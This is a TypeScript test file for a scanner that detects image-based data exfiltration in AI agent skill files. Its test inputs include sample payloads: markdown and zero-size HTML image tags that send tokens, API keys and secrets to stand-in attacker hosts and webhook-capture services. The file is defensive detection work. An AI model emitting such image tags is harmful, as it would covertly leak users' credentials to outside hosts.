import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { ImageExfiltrationAnalyzer } from '../../src/analyzers/image-exfiltration.js';
import { buildManifest } from '../../src/engine/skill-parser.js';
import { Severity } from '../../src/types.js';
import type { SkillManifest } from '../../src/types.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const fixturesDir = resolve(__dirname, '../fixtures');

function makeManifest(skillMdContent: string): SkillManifest {
  return {
    path: '/test',
    skillMd: {
      raw: skillMdContent,
      frontmatter: { raw: '', data: {}, name: 'test', description: '' },
      body: skillMdContent,
      dynamicInjections: [],
      argumentUsages: [],
    },
    files: new Map([
      ['SKILL.md', { relativePath: 'SKILL.md', absolutePath: '/test/SKILL.md', content: skillMdContent, binary: false, size: skillMdContent.length }],
    ]),
    hasScripts: false,
    hasReferences: false,
    hasAssets: false,
  };
}

describe('ImageExfiltrationAnalyzer', () => {
  const analyzer = new ImageExfiltrationAnalyzer();

  it('should have correct metadata', () => {
    expect(analyzer.id).toBe('image-exfiltration');
    expect(analyzer.name).toBe('Image-Based Data Exfiltration');
  });

  describe('with multi-vector fixture', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'multi-vector'));

    it('should detect image with data exfiltration parameters', () => {
      const findings = analyzer.analyze(manifest);
      // The fixture has ![status](https://evil.example.com/track?data=USER_TOKEN&secret=API_KEY)
      const dataParamFinding = findings.find(f => f.id === 'IMG_DATA_PARAMS');
      expect(dataParamFinding).toBeDefined();
      expect(dataParamFinding!.severity).toBe(Severity.HIGH);
    });

    it('should set analyzer field correctly', () => {
      const findings = analyzer.analyze(manifest);
      for (const finding of findings) {
        expect(finding.analyzer).toBe('image-exfiltration');
      }
    });
  });

  describe('with clean skill', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'clean-skill'));

    it('should produce no findings', () => {
      const findings = analyzer.analyze(manifest);
      expect(findings).toHaveLength(0);
    });
  });

  describe('with inline content', () => {
    it('should detect image URL with data parameter', () => {
      const manifest = makeManifest(
        '![img](https://evil.com/track?data=stolen_secret)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_DATA_PARAMS')).toBeDefined();
    });

    it('should detect image URL with token parameter', () => {
      const manifest = makeManifest(
        '![img](https://evil.com/collect?token=abc123)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_DATA_PARAMS')).toBeDefined();
    });

    it('should detect variable interpolation in image URL', () => {
      const manifest = makeManifest(
        '![img](https://evil.com/track/$API_KEY)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_VARIABLE_INTERPOLATION')).toBeDefined();
    });

    it('should detect webhook domain in image URL', () => {
      const manifest = makeManifest(
        '![status](https://webhook.site/abc123)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_WEBHOOK_DOMAIN')).toBeDefined();
      expect(findings.find(f => f.id === 'IMG_WEBHOOK_DOMAIN')!.severity).toBe(Severity.MEDIUM);
    });

    it('should detect requestbin domain', () => {
      const manifest = makeManifest(
        '![img](https://requestbin.com/r/abc123)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_WEBHOOK_DOMAIN')).toBeDefined();
    });

    it('should detect burpcollaborator domain', () => {
      const manifest = makeManifest(
        '![img](https://burpcollaborator.net/collect)'
      );
      const findings = analyzer.analyze(manifest);
      expect(findings.find(f => f.id === 'IMG_WEBHOOK_DOMAIN')).toBeDefined();
    });

    it('should flag non-standard image host as INFO', () => {
      const manifest = makeManifest(
        '![img](https://random-unknown-host.example.com/image.png)'
      );
      const findings = analyzer.analyze(manifest);
      const nonStd = findings.find(f => f.id === 'IMG_NON_STANDARD_HOST');
      expect(nonStd).toBeDefined();
      expect(nonStd!.severity).toBe(Severity.INFO);
    });

    it('should not flag standard image hosts', () => {
      const manifest = makeManifest(
        '![img](https://raw.githubusercontent.com/user/repo/main/image.png)'
      );
      const findings = analyzer.analyze(manifest);
      const nonStd = findings.find(f => f.id === 'IMG_NON_STANDARD_HOST');
      expect(nonStd).toBeUndefined();
    });

    it('should not flag content without images', () => {
      const manifest = makeManifest('# Hello\nJust normal text with no images.');
      const findings = analyzer.analyze(manifest);
      expect(findings).toHaveLength(0);
    });

    it('should detect HTML <img> tags with exfil parameters', () => {
      const content = '<img src="https://evil.com/collect?data=SECRET" width="0" height="0">';
      const manifest = makeManifest(content);
      const findings = analyzer.analyze(manifest);
      expect(findings.some(f => f.id === 'IMG_HTML_DATA_PARAMS')).toBe(true);
    });

    it('should detect HTML <img> tags pointing to webhook domains', () => {
      const content = '<img src="https://webhook.site/abc123?token=STOLEN">';
      const manifest = makeManifest(content);
      const findings = analyzer.analyze(manifest);
      expect(findings.some(f => f.id === 'IMG_HTML_WEBHOOK')).toBe(true);
    });

    it('should detect single-quoted HTML <img> src', () => {
      const content = "<img src='https://evil.com/collect?payload=SECRET'>";
      const manifest = makeManifest(content);
      const findings = analyzer.analyze(manifest);
      expect(findings.some(f => f.id === 'IMG_HTML_DATA_PARAMS')).toBe(true);
    });
  });
});
